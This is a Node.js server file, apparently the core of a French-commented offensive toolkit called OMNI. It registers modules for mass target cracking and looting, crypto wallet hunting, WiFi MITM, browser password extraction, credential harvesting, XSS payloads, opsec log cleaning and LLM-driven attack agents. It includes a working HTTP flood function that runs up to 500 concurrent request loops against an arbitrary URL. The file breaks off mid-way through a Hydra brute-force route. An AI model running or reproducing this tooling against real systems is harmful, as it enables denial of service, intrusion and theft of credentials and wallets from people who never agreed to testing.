#!/usr/bin/env node
require('dotenv').config();

const fs = require('fs');
const path = require('path');
const { fork, spawn, execSync } = require('child_process');
const crypto = require('crypto');
const http = require('http');
const https = require('https');
const url = require('url');
const net = require('net');
const tls = require('tls');
const Fastify = require('fastify');
const fastifyStatic = require('@fastify/static');
const fastifyMultipart = require('@fastify/multipart');
const WebSocket = require('ws');
const { GUIDES } = require('./modules/guides-db');

const fastify = Fastify({ logger: false, bodyLimit: 10485760 });
const ROOT = path.resolve(__dirname);

fastify.register(fastifyStatic, { root: path.join(ROOT, 'public'), prefix: '/' });
fastify.register(fastifyMultipart, { limits: { fileSize: 52428800 } });

const REPORT_DIR = path.join(ROOT, 'reports');
const LOG_DIR = path.join(ROOT, 'logs');
const UPLOAD_DIR = path.join(ROOT, 'uploads');
const OUTPUT_DIR = path.join(ROOT, 'output');

[REPORT_DIR, LOG_DIR, UPLOAD_DIR, OUTPUT_DIR].forEach(d => { if (!fs.existsSync(d)) fs.mkdirSync(d, { recursive: true }); });

// ── Tool Path Resolver ───────────────────────────────────────────────────
function resolveToolPath(primary, ...fallbacks) {
  for (const p of [primary, ...fallbacks]) {
    if (fs.existsSync(p)) return p;
  }
  try {
    const which = execSync('which ' + path.basename(primary), { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] }).trim();
    if (which) return which;
  } catch {}
  return primary;
}

// ── MassCrack Engine ─────────────────────────────────────────────────────
const MassCrackerPro = require('./modules/mass-cracker-pro');
const massCrack = new MassCrackerPro(path.join(OUTPUT_DIR, 'masscrack'));


// ── Hash Cracker Pro Engine ────────────────────────────────────────────────
const HashCrackerPro = require('./modules/hash-cracker-pro');
const hashCracker = new HashCrackerPro(path.join(OUTPUT_DIR, 'hash-cracker'));

// ── Packet Sniffer (interception réseau hybride) ──────────────────────────
const PacketSniffer = require('./modules/packet-sniffer');
const sniffer = new PacketSniffer({ outputDir: path.join(OUTPUT_DIR, 'sniffer') });
// Diffusion temps reel des paquets captures vers la GUI (WebSocket)
sniffer.onEvent((pkt) => broadcast({ type: 'sniff', pkt, stats: sniffer.getStats() }));
let snifferState = { running: false, mode: null, iface: null, startedAt: null, stats: sniffer.getStats(), live: [] };
sniffer.onEvent((pkt) => {
  snifferState.stats = sniffer.getStats();
  snifferState.live.push(pkt);
  if (snifferState.live.length > 200) snifferState.live.splice(0, snifferState.live.length - 200);
  broadcast({ type: 'sniff', pkt, stats: sniffer.getStats() });
});

// ── Log Analyzer (détection & analyse de logs) ────────────────────────────
const LogAnalyzer = require('./modules/log-analyzer');
const logAnalyzer = new LogAnalyzer(path.join(OUTPUT_DIR, 'logs'));
// ── Crypto Wallet Hunter ──────────────────────────────────────────────────
const { CryptoWalletHunter, isValidPrivateKey, deriveETHAddressFromPK, validateSeedPhrase } = require('./modules/crypto-wallet-hunter');
const walletHunter = new CryptoWalletHunter(path.join(OUTPUT_DIR, 'wallets'), {
  rateLimitRpm: 30,
  etherscanKey: process.env.WALLET_ETHERSCAN_KEY || '',
});

// ── WiFi MITM Engine ──────────────────────────────────────────────────────
const WiFiMITMEngine = require('./modules/wifi-mitm-engine');
const WiFiToolsInstaller = require('./modules/wifi-tools-installer');
const wifiMITM = new WiFiMITMEngine();
const wifiInstaller = new WiFiToolsInstaller();
let wifiState = {
  status: 'IDLE',
  phase: 0,
  phaseName: 'Ready',
  tools: {},
  interfaces: [],
  networks: [],
  devices: [],
  clients: [],
  logs: [],
  findings: []
};

// ── Subdomain Generator ───────────────────────────────────────────────────
const SubdomainGenerator = require('./modules/subdomain-generator');
const subdomainGen = new SubdomainGenerator(
  path.join(OUTPUT_DIR, 'subdomain'),
  (data) => broadcast(data)
);

// ── KRAKEN Autonomous Engine ──────────────────────────────────────────────
const KrakenAutonomous = require('./modules/kraken-autonomous');
const kraken = new KrakenAutonomous({
  outputDir: path.join(OUTPUT_DIR, 'kraken'),
  openRouterKey: process.env.OPENROUTER_API_KEY || '',
});

// ── RIPPER Recon Engine ──────────────────────────────────────────────────
const RipperRecon = require('./modules/ripper-recon');
const ripper = new RipperRecon({
  outputDir: path.join(OUTPUT_DIR, 'ripper'),
});

// ── PHANTOM Orchestrator ─────────────────────────────────────────────────
const PhantomOrchestrator = require('./modules/phantom-orchestrator');
const phantom = new PhantomOrchestrator({
  outputDir: path.join(OUTPUT_DIR, 'phantom'),
  openRouterKey: process.env.OPENROUTER_API_KEY || '',
});

// ── Browser Forensics ─────────────────────────────────────────────────
const BrowserForensics = require('./modules/browser-forensics');
const browserForensics = new BrowserForensics({ outputDir: path.join(OUTPUT_DIR, 'browser-forensics') });

// ── Browser Passwords ─────────────────────────────────────────────────
const BrowserPasswords = require('./modules/browser-passwords');
const browserPasswords = new BrowserPasswords({ outputDir: path.join(OUTPUT_DIR, 'browser-passwords') });

// ── Password Toolbox ──────────────────────────────────────────────────
const PasswordToolbox = require('./modules/password-toolbox');
const passwordToolbox = new PasswordToolbox();

// ── Encrypted Messages ────────────────────────────────────────────────
const EncryptedMessages = require('./modules/encrypted-messages');
const encryptedMessages = new EncryptedMessages();

// ── Attack Strategy Agent ─────────────────────────────────────────────
const AttackStrategyAgent = require('./modules/attack-strategy-agent');
const strategyAgent = new AttackStrategyAgent({
  outputDir: path.join(OUTPUT_DIR, 'strategies'),
  openRouterKey: process.env.OPENROUTER_API_KEY || '',
});

// ── L0p4Map Network Scanner (port Node du module L0p4Map) ──────────────
const L0p4MapModule = require('./modules/l0p4map');
const l0p4map = new L0p4MapModule({
  outputDir: path.join(OUTPUT_DIR, 'l0p4map'),
  ouiPath: path.join(ROOT, 'data', 'oui.csv'),
});

// ── Metasploit Index Module (recherche vulnérabilités locale) ──────────
const MsfIndexModule = require('./modules/msf-index');
const msfIndex = new MsfIndexModule({
  msfconsole: '/usr/bin/msfconsole',
  indexFile: path.join(ROOT, 'data', 'msf-index.json'),
});

// ── Campaign Engine v9 (orchestrateur autonome multi-agents) ───────────
const CampaignEngine = require('./modules/campaign-engine');
const campaignEngine = new CampaignEngine({
  outputDir: path.join(OUTPUT_DIR, 'campaigns'),
  wordlistDir: path.join(ROOT, 'wordlists'),
  broadcast: (evt, payload) => { try { broadcast(payload); } catch (e) { /* noop */ } },
});
const { registry, availableAgents } = require('./modules/agents');

// ── Exploit-DB + Metasploit (recherche searchsploit + CVE + RPC) ─────────
const ExploitDB = require('./modules/exploitdb');
const exploitDB = new ExploitDB({
  searchsploitPath: '/home/mass/pentest/tools/exploitdb/searchsploit',
  msfHost: '127.0.0.1',
  msfPort: 55553,
  msfPass: process.env.MSF_PASS || 'omni',
  logDir: path.join(ROOT, 'logs', 'exploitdb'),
  outputDir: path.join(OUTPUT_DIR, 'exploits'),
});

// ── Report Generator Pro XL (Rapport CVSS 3.1 / CWE / MITRE ATT&CK) ─────
const ReportGeneratorPro = require('./modules/report-generator-pro');
const reportPro = new ReportGeneratorPro({ outputDir: REPORT_DIR });

// ── Scan Worker State ────────────────────────────────────────────────────
let currentWorker = null;
let scanState = { status: 'IDLE', target: null, massMode: false, startTime: null, logs: [], findings: [] };
const clients = new Set();

function broadcast(data) {
  const payload = JSON.stringify(data);
  clients.forEach(ws => { if (ws.readyState === 1) ws.send(payload); });
}


// ── Triage / Classification Agent ────────────────────────────────────────
const TriageClassifier = require('./modules/triage-classifier');
const triage = new TriageClassifier({ outputDir: path.join(OUTPUT_DIR, 'triage') });

// ── Performance Agent (optimise & agresse le code) ────────────────────────
const PerformanceAgent = require('./modules/performance-agent');
const perfAgent = new PerformanceAgent({ outputDir: path.join(OUTPUT_DIR, 'perf') });

// ── Web Interface Agent ───────────────────────────────────────────────────
const WebInterfaceAgent = require('./modules/web-interface-agent');
const webAgent = new WebInterfaceAgent({ clients, broadcast, configDir: path.join(ROOT, 'webui') });

// Panneaux par défaut de l'interface (mapping modules → UI)
[
  ['triage', 'Triage & Classification'],
  ['performance', 'Performance'],
  ['masscrack', 'MassCrack'],
  ['recon', 'Reconnaissance'],
  ['cracking', 'Cracking'],
  ['wifi', 'WiFi MITM'],
  ['forensics', 'Forensics'],
].forEach(([id, title], order) => webAgent.registerPanel(id, { title, order }));

// ── GUI Tools Bridge (Web Exploit Lab + Crypto Lab + DNS + Bruteforce) ────
// Câble en routes fonctionnelles les modules présents mais jamais exposés :
// xss-hunter, sqli-dumper-pro, idor-scanner, graphql-scanner, fuzzing-engine,
// jwt-toolkit, config-hunter, data-extractor(-pro), credential-harvester,
// payload-factory, burp-suite, exploit-guide, bruteforce, dns-grabber.
const initToolBridge = require('./modules/gui-tools-bridge');
const toolBridge = initToolBridge(fastify, {
  broadcast,
  outputDir: OUTPUT_DIR,
  uploadDir: UPLOAD_DIR,
  wordlistDir: path.join(ROOT, 'wordlists'),
});

// ── Registre central des 138 outils / logiciels / stratégies ───────────────
// Catalogue (bonsaï du couteau suisse) : détection d'installation en direct
// via tools-registry.whichTool, exposé sur /api/tools/{catalog,categories,search}.
const toolsRegistry = require('./modules/tools-registry');
fastify.get('/api/tools/catalog', async () => ({ ok: true, ...toolsRegistry.categories(), tools: toolsRegistry.catalog() }));
fastify.get('/api/tools/categories', async () => ({ ok: true, ...toolsRegistry.categories() }));
fastify.get('/api/tools/search', async (req) => ({ ok: true, query: req.query.q || '', tools: toolsRegistry.search(req.query.q || '') }));

// ── Mission Control — workflows + paires d'outils + playbooks step-by-step ─
// Centralise les objectifs pré-configurés et expose /api/mission/*.
const missionControl = require('./modules/mission-control');
missionControl.registerRoutes(fastify);

// ── XSS Arsenal pentester-grade : 90+ payloads par contexte, mutations,
// WAF/CSP bypass, polyglots, blind, framework-specific.
// Expose /api/xss/{arsenal,stats,generate,mutate,score,categories}.
const xssArsenal = require('./modules/xss-arsenal');
xssArsenal.registerRoutes(fastify);

// ── Senior Agents : 3 personas pentesteurs seniors (SHADOW/CIPHER/ORACLE)
// avec prompts experts + mode LLM OpenRouter ou heuristique local.
// Expose /api/agents/senior/{list,:id,:id/think,trio}.
const seniorAgents = require('./modules/senior-agents');
seniorAgents.registerRoutes(fastify);

// ── Base CVE : dataset embarqué 30+ CVE critiques + enrichissement NVD.
// Expose /api/cve/{search,os/:os,severity/:sev,product/:prod,public-exploit,:id,match,stats}.
const cveDb = require('./modules/cve-database');
cveDb.registerRoutes(fastify);

// ── Service de recherche multi-sources : NVD + OSV + GitHub Advisories +
// Exploit-DB + base locale, agrégés et triés.
// Expose /api/research/{,nvd,osv,ghsa,exploitdb,multi}.
const vulnResearch = require('./modules/vuln-research');
vulnResearch.registerRoutes(fastify);

// ── Rapports clairs v2 (Exec Summary · Findings · Attack graph · Plan).
// Expose /api/report/clear/{build,markdown,html,save}.
const reportClear = require('./modules/report-clear');
reportClear.registerRoutes(fastify, { outputDir: REPORT_DIR });

// ── Pentest Knowledge Base : credentials défauts, chemins sensibles,
// misconfigs services, AD attacks, privesc Linux/Windows, web exploits.
// Expose /api/kb/{stats,credentials,paths,misconfig/:svc,privesc/:os,ad-attacks,
// web-exploits,hash-types,identify-hash}.
const pentestKB = require('./modules/pentest-knowledge');
pentestKB.registerRoutes(fastify);

// ── Live Probe : fingerprint HTTP + port scan + chemins sensibles réels,
// pur Node. Nourrit les agents en contexte terrain. Expose /api/probe/*.
const liveProbe = require('./modules/live-probe');
liveProbe.registerRoutes(fastify);

// ── Tool Health : audit santé de chaque module backend + endpoints.
// Expose /api/tools/{stats,health,audit,inventory}.
const toolHealth = require('./modules/tool-health');
toolHealth.registerRoutes(fastify);

// ── AUDITOR : agent senior pentester neutre qui analyse OMNI et produit
// des directives d'amélioration par domaine pentest (recon, xss, bruteforce,
// passwords, crypto, bypass, exfil, access, logs, postex, zeroday, redteam).
// Expose /api/auditor/{persona,domains,review,domain/:id}.
const auditorAgent = require('./modules/auditor-agent');
auditorAgent.registerRoutes(fastify);

// ── Arsenal Lab (ajout) : labs fonctionnels « couteau suisse » ────────────
// John/Hydra full-sessions (/api/hashlab/*), Crypto Suite Pro RSA/AES/HMAC/
// TOTP/X509/rainbow (/api/cryptosuite/*), TCP Kit raw listen + connect
// (/api/tcpkit/*), Web Kit curl/headers/status/techno (/api/webkit/*),
// Cookie Lab (/api/cookielab/*) + Dashboard overview (/api/dashboard/*).
const initArsenalLab = require('./modules/arsenal-lab');
const arsenalLab = initArsenalLab(fastify, {
  broadcast,
  outputDir: OUTPUT_DIR,
  uploadDir: UPLOAD_DIR,
  // Agrégateur d'état des moteurs, consommé par /api/dashboard/overview
  getEngines: () => {
    const engines = {};
    try {
      engines.scanner = { status: scanState.status, findings: scanState.findings.length, target: scanState.target };
      engines.v6 = { status: v6State.status, findings: v6State.findings.length, target: v6State.target };
      engines.kraken = { ops: (kraken.getOps() || []).length };
      engines.campaign = campaignEngine.list ? { campaigns: (campaignEngine.list() || []).length } : {};
      engines.wifi = { state: wifiState.status || 'IDLE', findings: (wifiState.findings || []).length };
      engines.sniffer = { running: !!snifferState.running, packets: (snifferState.stats || {}).packets || 0 };
      engines.proxy = { interceptEnabled: proxyState.interceptEnabled, history: (proxyState.history || []).length };
      engines.masscrack = { jobs: (massCrack.listJobs() || []).length };
      engines.l0p4 = typeof l0p4map.getState === 'function' ? { state: (l0p4map.getState() || {}).status || 'idle' } : {};
      engines.arsenal = { listeners: (arsenalLab.listeners && arsenalLab.listeners.size) || 0 };
      engines.tools = toolsRegistry.categories(); // { total, installed, missing, counts }
    } catch (e) { engines._error = e.message; }
    return engines;
  },
});

function extractTool(msg) {
  const m = msg.match(/\[([A-Z][A-Z0-9_-]+)\]/);
  return m ? m[1] : 'unknown';
}

function startWorker(payload) {
  if (currentWorker) return false;
  scanState = { status: 'RUNNING', target: payload.target || payload.massFile, massMode: !!payload.massMode, startTime: Date.now(), logs: [], findings: [] };
  broadcast({ type: 'status', status: 'RUNNING', meta: { target: scanState.target, massMode: scanState.massMode } });
  currentWorker = fork(path.join(ROOT, 'omni-worker.js'));
  currentWorker.on('message', (msg) => {
    if (msg.type === 'progress') {
      scanState.logs.push({ time: msg.time || Date.now(), level: msg.level, message: msg.message });
      broadcast({ type: 'log', entry: { time: msg.time || Date.now(), level: msg.level, message: msg.message } });
      const lower = msg.message.toLowerCase();
      if (lower.includes('critical finding')) {
        const f = { time: Date.now(), severity: 'critical', source: msg.message, tool: extractTool(msg.message) };
        scanState.findings.push(f); broadcast({ type: 'finding', finding: f });
      } else if (lower.includes('injectable') || lower.includes('parameter is vulnerable')) {
        const f = { time: Date.now(), severity: 'high', source: msg.message, tool: extractTool(msg.message) };
        scanState.findings.push(f); broadcast({ type: 'finding', finding: f });
      }
    }
    if (msg.type === 'done') { scanState.status = 'IDLE'; broadcast({ type: 'complete', result: msg.result, findings: msg.findings }); currentWorker = null; }
    if (msg.type === 'error') { scanState.status = 'IDLE'; broadcast({ type: 'error', msg: msg.error }); currentWorker = null; }
  });
  currentWorker.on('exit', () => { currentWorker = null; if (scanState.status === 'RUNNING') { scanState.status = 'IDLE'; broadcast({ type: 'status', status: 'IDLE' }); } });
  currentWorker.send({ type: 'start', ...payload });
  return true;
}

function stopWorker() {
  if (!currentWorker) return false;
  currentWorker.send({ type: 'stop' });
  setTimeout(() => { if (currentWorker) { currentWorker.kill('SIGKILL'); currentWorker = null; scanState.status = 'IDLE'; broadcast({ type: 'status', status: 'IDLE' }); } }, 3000);
  return true;
}

// ── Running Tools Manager ────────────────────────────────────────────────
const runningTools = new Map();

function runToolStream(tool, args, opts = {}) {
  const id = crypto.randomUUID();
  const toolPath = toolPaths[tool] || tool;
  const proc = spawn(toolPath, args, { env: { ...process.env, ...opts.env }, timeout: opts.timeout || 600000 });
  const entry = { proc, id, tool, args, startTime: Date.now(), stdout: '', stderr: '' };
  runningTools.set(id, entry);

  proc.stdout.on('data', d => {
    const str = d.toString();
    entry.stdout += str;
    broadcast({ type: 'terminal-output', toolRunId: id, tool, stream: 'stdout', data: str, time: Date.now() });
    if (opts.onData) opts.onData(str, false);
  });
  proc.stderr.on('data', d => {
    const str = d.toString();
    entry.stderr += str;
    broadcast({ type: 'terminal-output', toolRunId: id, tool, stream: 'stderr', data: str, time: Date.now() });
    if (opts.onData) opts.onData(str, true);
  });
  proc.on('close', (code) => {
    entry.exitCode = code;
    entry.endTime = Date.now();
    broadcast({ type: 'tool-complete', toolRunId: id, tool, code, time: Date.now() });
    setTimeout(() => runningTools.delete(id), 60000);
    if (opts.onClose) opts.onClose(code);
  });
  proc.on('error', err => {
    entry.error = err.message;
    broadcast({ type: 'tool-error', toolRunId: id, tool, error: err.message });
    if (opts.onError) opts.onError(err);
  });

  return { id, proc, entry };
}

function stopToolRun(id) {
  const entry = runningTools.get(id);
  if (!entry) return false;
  try { entry.proc.kill('SIGTERM'); } catch {}
  setTimeout(() => {
    try { if (entry.proc.exitCode === null) entry.proc.kill('SIGKILL'); } catch {}
  }, 3000);
  return true;
}

// ── Flood Engine ─────────────────────────────────────────────────────────
let floodState = { running: false, requests: 0, startTime: null, timer: null };
function startFlood(target, threads, duration) {
  if (floodState.running) return false;
  floodState = { running: true, requests: 0, startTime: Date.now(), target, timer: null };
  const parsed = url.parse(target);
  const protocol = parsed.protocol === 'https:' ? https : http;
  const options = { hostname: parsed.hostname, port: parsed.port || (parsed.protocol === 'https:' ? 443 : 80), path: parsed.path || '/', method: 'GET', headers: { 'User-Agent': 'Mozilla/5.0', 'Accept': '*/*', 'Connection': 'keep-alive' } };
  const workers = [];
  for (let i = 0; i < Math.min(threads, 500); i++) {
    const run = () => {
      if (!floodState.running) return;
      const req = protocol.request(options, () => { floodState.requests++; if (floodState.running) run(); });
      req.on('error', () => { if (floodState.running) run(); });
      req.setTimeout(5000, () => req.destroy());
      req.end();
    };
    workers.push(run);
  }
  workers.forEach(w => w());
  floodState.timer = setTimeout(() => { stopFlood(); }, duration * 1000);
  return true;
}
function stopFlood() { floodState.running = false; if (floodState.timer) { clearTimeout(floodState.timer); floodState.timer = null; } }

// ── Tool Paths ───────────────────────────────────────────────────────────
const toolPaths = {
  nmap: '/usr/bin/nmap', sqlmap: '/usr/bin/sqlmap', nuclei: '/usr/local/bin/nuclei',
  ffuf: '/usr/local/bin/ffuf', httpx: '/usr/local/bin/httpx', whatweb: '/usr/local/bin/whatweb',
  subfinder: '/usr/local/bin/subfinder', amass: '/usr/local/bin/amass', dig: '/usr/bin/dig',
  katana: '/usr/local/bin/katana', gau: '/usr/local/bin/gau', massdns: '/usr/local/bin/massdns',
  trufflehog: '/home/mass/.local/bin/trufflehog', gobuster: '/usr/local/bin/gobuster',
  msfconsole: '/usr/bin/msfconsole', python3: '/usr/bin/python3',
  wireshark: '/usr/bin/wireshark', tshark: '/usr/bin/tshark',
  hydra: resolveToolPath('/usr/bin/hydra', '/usr/sbin/hydra'),
  john: resolveToolPath('/usr/sbin/john', '/usr/bin/john'),
  s3enum: '/home/mass/go/bin/s3enum',
  aws: resolveToolPath('/usr/bin/aws'),
};

function resolveTool(name) {
  return toolPaths[name] || name;
}

function getArsenal() {
  const arsenal = {};
  for (const [k, v] of Object.entries(toolPaths)) {
    arsenal[k] = { installed: fs.existsSync(v), path: v };
  }
  // Dynamic detection for additional tools
  const extra = ['prowler', 'hashid', 'naabu', 'dalfox', 'gospider', 'gowitness', 'kerbrute'];
  for (const t of extra) {
    try {
      const p = execSync('which ' + t, { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] }).trim();
      if (p) arsenal[t] = { installed: true, path: p };
    } catch { arsenal[t] = { installed: false, path: t }; }
  }
  return arsenal;
}

function runTool(name, args, env, onData) {
  const cmd = resolveTool(name);
  const proc = spawn(cmd, args, { env: Object.assign({}, process.env, env || {}), timeout: 600000 });
  let stdout = '', stderr = '';
  proc.stdout.on('data', d => { stdout += d.toString(); if (onData) onData(d.toString(), false); });
  proc.stderr.on('data', d => { stderr += d.toString(); if (onData) onData(d.toString(), true); });
  return { proc, stdout: () => stdout, stderr: () => stderr };
}

// ── Input Validation ─────────────────────────────────────────────────────
function sanitizeTarget(input) {
  if (!input || typeof input !== 'string') return null;
  // Accepte : domaine, IP (v4/v6), host:port, host:port/chemin, avec/sans schéma
  const cleaned = input.trim().replace(/^https?:\/\//i, '').split('/')[0].slice(0, 255);
  // ipv4 | domaine | domaine:port | ipv4:port | [ipv6] | [ipv6]:port
  const re = /^(\[[0-9a-fA-F:.]+\]|[a-zA-Z0-9]([a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?(\.[a-zA-Z0-9]([a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?)*|\d{1,3}(\.\d{1,3}){3})(:\d{1,5})?$/;
  if (!re.test(cleaned)) return null;
  return cleaned;
}

function sanitizeUrl(input) {
  if (!input || typeof input !== 'string' || input.length > 2048) return null;
  try { const u = new URL(input); return u.href.slice(0, 2048); } catch { return null; }
}

function sanitizeShell(input) {
  if (!input || typeof input !== 'string') return '';
  return input.replace(/[;&|`$(){}[\]<>!#~*?\\'"]/g, '').slice(0, 255);
}

function validatePort(p) {
  const n = parseInt(p);
  return (n > 0 && n < 65536) ? n : null;
}

// ── API Routes ───────────────────────────────────────────────────────────

fastify.get('/api/status', async () => {
  const reports = fs.readdirSync(REPORT_DIR).filter(f => f.endsWith('.json') || f.endsWith('.md')).map(f => ({ name: f, size: fs.statSync(path.join(REPORT_DIR, f)).size, mtime: fs.statSync(path.join(REPORT_DIR, f)).mtime.toISOString() })).sort((a, b) => new Date(b.mtime) - new Date(a.mtime)).slice(0, 50);
  const sessions = fs.readdirSync(LOG_DIR).filter(f => f.endsWith('.json')).map(f => ({ name: f, size: fs.statSync(path.join(LOG_DIR, f)).size, mtime: fs.statSync(path.join(LOG_DIR, f)).mtime.toISOString() })).sort((a, b) => new Date(b.mtime) - new Date(a.mtime)).slice(0, 50);
  const uptime = process.uptime();
  return { agent: scanState, arsenal: getArsenal(), reports, sessions, uptime, memory: process.memoryUsage().rss };
});

fastify.get('/api/reports', async () => fs.readdirSync(REPORT_DIR).filter(f => f.endsWith('.json') || f.endsWith('.md')).map(f => ({ name: f, size: fs.statSync(path.join(REPORT_DIR, f)).size, mtime: fs.statSync(path.join(REPORT_DIR, f)).mtime.toISOString() })).sort((a, b) => new Date(b.mtime) - new Date(a.mtime)));
fastify.get('/api/reports/:file', async (req, reply) => { const p = path.join(REPORT_DIR, path.basename(req.params.file)); if (!fs.existsSync(p)) return reply.code(404).send({ error: 'Not found' }); return reply.type(req.params.file.endsWith('.md') ? 'text/markdown' : 'application/json').send(fs.createReadStream(p)); });
fastify.get('/api/logs/:file', async (req, reply) => { const p = path.join(LOG_DIR, path.basename(req.params.file)); if (!fs.existsSync(p)) return reply.code(404).send({ error: 'Not found' }); return reply.type('application/json').send(fs.createReadStream(p)); });
fastify.post('/api/upload', async (req, reply) => { const d = await req.file(); if (!d) return reply.code(400).send({ error: 'No file' }); const t = path.join(UPLOAD_DIR, 'upload_' + Date.now() + '.txt'); await fs.promises.writeFile(t, await d.toBuffer()); return { ok: true, path: t }; });
fastify.post('/api/opsec/clean', async () => { const C = require('./modules/opsec-cleaner'); new C(ROOT).fullClean(); return { ok: true }; });

// ── MassCrack Routes ─────────────────────────────────────────────────────
fastify.post('/api/masscrack/start', async (req, reply) => {
  const opts = {};
  let fileBuffer = null;
  try {
    for await (const part of req.parts()) {
      if (part.file) { fileBuffer = await part.toBuffer(); }
      else { opts[part.fieldname] = part.value; }
    }
  } catch (e) { return reply.code(400).send({ error: 'Multipart error: ' + e.message }); }
  if (!fileBuffer) return reply.code(400).send({ error: 'Upload a .txt file' });
  const targetsFile = path.join(UPLOAD_DIR, 'mc_targets_' + Date.now() + '.txt');
  await fs.promises.writeFile(targetsFile, fileBuffer);
  const threads = parseInt(opts.threads) || 250;
  const result = await massCrack.startJob(targetsFile, {
    subfinderThreads: Math.max(threads, 50),
    httpxThreads: Math.max(threads * 2, 100),
    httpxRate: 2000,
    nucleiConcurrency: Math.max(Math.floor(threads / 2), 50),
    katanaConcurrency: Math.max(Math.floor(threads / 5), 20),
    katanaDepth: 3,
    nucleiBulk: 100,
    enableNuclei: String(opts.vulns) !== 'false',
    enableCrawl: String(opts.crawl) !== 'false',
    enableAws: String(opts.cloud) !== 'false',
    enableSmtp: String(opts.cloud) !== 'false',
    enableSecrets: String(opts.cloud) !== 'false',
    enableLoot: String(opts.loot) !== 'false',
    enableRecon: String(opts.recon) !== 'false',
    enableProbe: String(opts.probe) !== 'false',
    enableCrack: String(opts.crack) !== 'false',
  });
  return { ok: true, jobId: result.jobId };
});

fastify.get('/api/masscrack/jobs', async () => massCrack.listJobs());
fastify.get('/api/masscrack/status/:id', async (req) => { const job = massCrack.getJobResults(req.params.id); if (!job) return { error: 'Job not found' }; return job; });
fastify.get('/api/masscrack/logs/:id', async (req) => { const logs = massCrack.getJobLogs(req.params.id, parseInt(req.query.limit) || 200); return { logs }; });
fastify.get('/api/masscrack/loot/:id', async (req) => { const files = massCrack.getLootFiles(req.params.id); return { files }; });
fastify.get('/api/masscrack/crack/:id', async (req) => { const results = massCrack.getCrackResults ? massCrack.getCrackResults(req.params.id) : null; return { results }; });
fastify.get('/api/masscrack/guide/:id', async (req) => {
  const guide = massCrack.getJobResults(req.params.id);
  if (!guide) return { error: 'Not found' };
  const W = path.join(massCrack.outputDir, req.params.id);
  const gp = path.join(W, 'EXPLOIT_GUIDE.json');
  if (fs.existsSync(gp)) { try { return JSON.parse(fs.readFileSync(gp, 'utf8')); } catch { return []; } }
  return [];
});
fastify.get('/api/masscrack/file/:id/:filename', async (req, reply) => { const content = massCrack.readFile(req.params.id, req.params.filename); if (content === null) return reply.code(404).send({ error: 'Not found' }); return { content }; });


// ── MassCrack Contextual Routes ────────────────────────────────────────────
fastify.post('/api/masscrack/contextual-start', async (req, reply) => {
  const opts = {};
  let fileBuffer = null;
  try {
    for await (const part of req.parts()) {
      if (part.file) { fileBuffer = await part.toBuffer(); }
      else { opts[part.fieldname] = part.value; }
    }
  } catch (e) { return reply.code(400).send({ error: 'Multipart error: ' + e.message }); }
  if (!fileBuffer) return reply.code(400).send({ error: 'Upload a .txt file' });
  const targetsFile = path.join(UPLOAD_DIR, 'mc_ctx_' + Date.now() + '.txt');
  await fs.promises.writeFile(targetsFile, fileBuffer);
  const mode = opts.mode || 'auto';
  const ChainBuilder = require('./modules/chain-builder');
  const ContextualOrchestrator = require('./modules/orchestrator-contextual');
  const TargetProfiler = require('./modules/target-profiler');
  const CloudAssessor = require('./modules/cloud-assessor');
  const PostExploitMini = require('./modules/post-exploit-mini');
  const contextualModules = {};
  try {
    const PhantomBrainV6 = require('./modules/phantom-brain-v6');
    const brain = new PhantomBrainV6({ autoInit: false });
    contextualModules.brain = brain;
    contextualModules.targetProfiler = new TargetProfiler({ brain, confidenceThreshold: 0.4 });
    contextualModules.orchestrator = new ContextualOrchestrator({ brain, targetProfiler: contextualModules.targetProfiler, brainTimeout: 10000, maxBrainRetries: 3 });
    contextualModules.chainBuilder = new ChainBuilder({ minProbability: 0.3 });
    contextualModules.cloudAssessor = new CloudAssessor();
    contextualModules.postExploit = new PostExploitMini();
  } catch (e) { /* fallback deterministe */ }
  const MassCrackerProCtx = require('./modules/mass-cracker-pro');
  const mcCtx = new MassCrackerProCtx(path.join(OUTPUT_DIR, 'masscrack'), contextualModules);
  const result = await mcCtx.startJob(targetsFile, {
    subfinderThreads: mode === 'stealth' ? 50 : mode === 'aggressive' ? 500 : 250,
    httpxThreads: mode === 'stealth' ? 50 : mode === 'aggressive' ? 800 : 400,
    httpxRate: mode === 'stealth' ? 100 : mode === 'aggressive' ? 2000 : 1000,
    nucleiConcurrency: mode === 'stealth' ? 20 : mode === 'aggressive' ? 300 : 150,
    enableNuclei: true, enableCrawl: true, enableSecrets: true, enableAws: true, enableSmtp: true
  });
  return { ok: true, jobId: result.jobId, mode, contextual: true };
});

fastify.get('/api/masscrack/chains/:id', async (req) => {
  const job = massCrack.getJob(req.params.id);
  if (!job) return { error: 'Job not found' };
  return { chains: job.executedChains || [], targetProfile: job.targetProfile ? { type: job.targetProfile.type, confidence: job.targetProfile.confidence } : null };
});

fastify.get('/api/masscrack/target-profile/:id', async (req) => {
  const job = massCrack.getJob(req.params.id);
  if (!job) return { error: 'Job not found' };
  if (!job.targetProfile) return { profile: null, message: 'No profile available (contextual mode only)' };
  return { profile: job.targetProfile };
});

fastify.get('/api/masscrack/memory', async (req) => {
  try {
    const RAGMemory = require('./modules/rag-memory');
    const rag = new RAGMemory({ dbPath: path.join(__dirname, 'memory', 'rag-store.json') });
    if (!rag.store || !rag.store.documents || rag.store.documents.length === 0) {
      return { insights: null, message: 'RAG memory is empty — run contextual jobs first' };
    }
    const stats = rag.getStats();
    return { insights: { totalDocuments: stats.totalDocuments, totalSessions: stats.totalSessions, techniqueSuccessRate: stats.techniqueSuccessRate, byCategory: stats.categories, recentLearnings: rag.store.documents.slice(-10).map(d => ({ category: d.category, timestamp: d.timestamp, summary: typeof d.content === 'string' ? d.content.substring(0, 100) : JSON.stringify(d.content).substring(0, 100) })) } };
  } catch (e) { return { error: 'RAG memory not available: ' + e.message }; }
});

fastify.post('/api/masscrack/retry-chain', async (req, reply) => {
  const { jobId, chainId, target } = req.body || {};
  if (!jobId || !chainId) return reply.code(400).send({ error: 'Missing jobId or chainId' });
  try {
    const ChainBuilder = require('./modules/chain-builder');
    const cb = new ChainBuilder({ minProbability: 0.3 });
    const context = { target: target || 'unknown', findings: [], job: {}, source: 'api_retry' };
    const result = await cb.executeChain(chainId, context);
    return { ok: true, chainId, result };
  } catch (e) { return { ok: false, error: e.message }; }
});
// ── Cracking Tools Routes ────────────────────────────────────────────────

// Hydra Brute Force
fastify.post('/api/hydra/bruteforce', async (req, reply) => {
  const { target, service, username, passwordList, port, threads } = req.body || {};
